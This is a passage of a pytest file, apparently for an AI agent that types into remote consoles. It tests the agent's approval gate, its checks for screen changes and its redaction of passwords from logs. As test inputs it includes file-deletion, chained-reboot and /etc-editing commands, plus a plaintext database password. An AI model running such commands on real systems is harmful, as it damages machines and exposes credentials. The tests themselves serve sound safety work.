    look = "type \"printf '%s\\\\n' '--- {} ---'; caddy adapt --config /etc/caddy/Caddyfile | head -n {}\""
    looks = [x for i in range(4) for x in (look.format(i, 80 + i), "press return")]
    actions, asked = run(monkeypatch, *looks)
    assert [a for a in actions[::2]] == ["allow", "allow", "deny", "allow"] and not asked
    # After a change the same look shows something else.
    again = [look.format(1, 80), "press return"]
    actions, _ = run(monkeypatch, *again, *again, 'type "touch /tmp/x"', "press return", *again)
    assert "deny" not in actions


def test_it_does_not_type_on_a_screen_it_has_not_seen(monkeypatch):
    def screen(shade):
        out = io.BytesIO()
        Image.new("L", (64, 64), shade).save(out, "JPEG")
        return Frame(out.getvalue(), 64, 64, time.monotonic() + 5)

    async def go(before, after, clicks=True):
        gate = object.__new__(WireGate)

        async def wait_for(predicate, timeout):
            return after if predicate(after) else None

        gate.s = SimpleNamespace(ring=SimpleNamespace(wait_for=wait_for, newest=lambda: after))
        gate.planned, gate.clicked_t = before, time.monotonic()
        gate.clicked_on = before if clicks else None
        gate.clicked_at = None
        return await gate.moved_on()

    black, white = screen(0), screen(255)
    assert asyncio.run(go(black, white)) is True
    assert asyncio.run(go(black, screen(0))) is False
    assert asyncio.run(go(black, white, clicks=False)) is False


def test_a_change_elsewhere_does_not_hold_what_is_typed():
    # Real case, 2026-12-24 15:17: the previews over the taskbar, after a click into the console.
    def screen(*boxes, title="Proxmox"):
        img = Image.new("L", (1920, 1080), 0)
        for box in boxes:
            img.paste(200, box)
        out = io.BytesIO()
        img.save(out, "JPEG")
        return Frame(out.getvalue(), 1920, 1080, 0.0, meta={"front_title": title})

    before, previews, chosen = screen(), screen((600, 830, 1300, 1010)), screen((20, 385, 360, 400))
    assert circles.same_around(before, previews, 900, 730)
    assert circles.same_around(before, screen((895, 725, 907, 744)), 900, 730), "the pointer"
    assert not circles.same_around(before, chosen, 128, 392), "another machine in the list"
    assert not circles.same_around(before, screen(title="Scanopy"), 900, 730)


def test_a_command_it_asked_for_is_in_the_record(tmp_path, monkeypatch):
    monkeypatch.setenv(sent_images.ENV, str(tmp_path / "t"))
    run(monkeypatch, 'type "sed -i s/a/b/ /etc/x; echo TOKEN=hunter2"', answer=False)
    kept = (tmp_path / "t" / "console.txt").read_text("utf-8")
    assert "asked: sed -i s/a/b/ /etc/x" in kept and "hunter2" not in kept


def test_a_no_and_what_the_task_did_not_type(monkeypatch):
    assert run(monkeypatch, 'type "rm x"', answer=False)[0] == ["deny"]
    for lines in (
        ["press return"],  # the user's own line may be there
        ["press up", "press return"],
        ['type "ls"', "press tab", "press return"],
        ["click 5 5 right", "press return"],
        ['type "ls"', "press ctrl+v", "press return"],
        ["press y"],
        ['type "echo "', 'type "; reboot"', "press return"],
    ):
        _, asked = run(monkeypatch, *lines)
        assert len(asked) == 1, (lines, asked)
    _, asked = run(monkeypatch, "press up", "press return")
    assert UNKNOWN in asked[0]


def test_the_wait_for_an_answer_is_not_the_tasks_time():
    async def go():
        s = Session(Config(provider="fake:"))
        s.planning = SimpleNamespace(cfg=SimpleNamespace(max_seconds=420.0))
        async with asyncio.timeout(100) as s.task_limit:
            before = s.task_limit.when()
            s.waited_for_user(1800)
            s.waited_for_user(8 - 1800)
            return s.task_limit.when() - before, s.planning.cfg.max_seconds

    assert asyncio.run(go()) == (pytest.approx(8), 428.0)


def test_the_record_has_the_commands_and_not_a_password(tmp_path, monkeypatch):
    monkeypatch.setenv(sent_images.ENV, str(tmp_path / "t"))
    sent_images.keep_console("pct list")
    sent_images.keep_console("hunter2 is mine")
    sent_images.keep_console("sudo psql postgresql://u:hunter2@h/db --password hunter2")
    sent_images.keep_console("echo DB_PASSWORD='hunter2' >> x\nls")
    kept = (tmp_path / "t" / "console.txt").read_text("utf-8")
    assert "pct list" in kept and "[15 chars]" in kept and kept.count("\n") == 5
    assert "hunter2" not in kept
    for line in (
        "xcaddy build --with github.com/caddy-dns/cloudflare",
        "install -m 0755 ./caddy /usr/bin/caddy",
        "./caddy list-modules",
    ):
        sent_images.keep_console(line)
        assert line in (tmp_path / "t" / "console.txt").read_text("utf-8")


def test_a_click_on_what_has_changed_is_not_asked_and_noise_is_no_change(monkeypatch):
    as_brain_host(monkeypatch, "windows")
    # Real case, 2026-12-24 17:53: a yes for a click that could not run any more.
    from io import BytesIO

    from PIL import Image

    from freefall.server.dispatch import CHANGED_THERE, stale
    from freefall.types import Frame

    def frame(grey, t):
        out = BytesIO()
        Image.new("RGB", (200, 100), (grey,) * 3).save(out, "PNG")
        return Frame(out.getvalue(), 200, 100, t, meta={"front_title": "Scanopy"})

    old, noise, other = frame(100, 1), frame(104, 5), frame(180, 5)
    cmd = parse_line("click 50 50")
    assert not stale(cmd, old, noise, 9) and stale(cmd, old, other, 9)

    async def label(value):
        pass

    async def request(*a, **k):
        raise AssertionError("asked")

    s = SimpleNamespace(cfg=Config(), mode="drive", state={}, held=set(), typed_line=TypedLine(), cmd_id="c")
    s.platform, s.confirmations, s.only_sensitive, s.label, s.request = "windows", True, True, label, request
    s.clock, s.ring = SimpleNamespace(now=lambda: 9), SimpleNamespace(newest=lambda: other)
    gate = WireGate(s, LocalDecider())
    gate.planned = old
    assert asyncio.run(gate.ask(cmd, SimpleNamespace(reason="risk 1.00 >= 0.6", force=False))) is False
    assert gate.tell == CHANGED_THERE
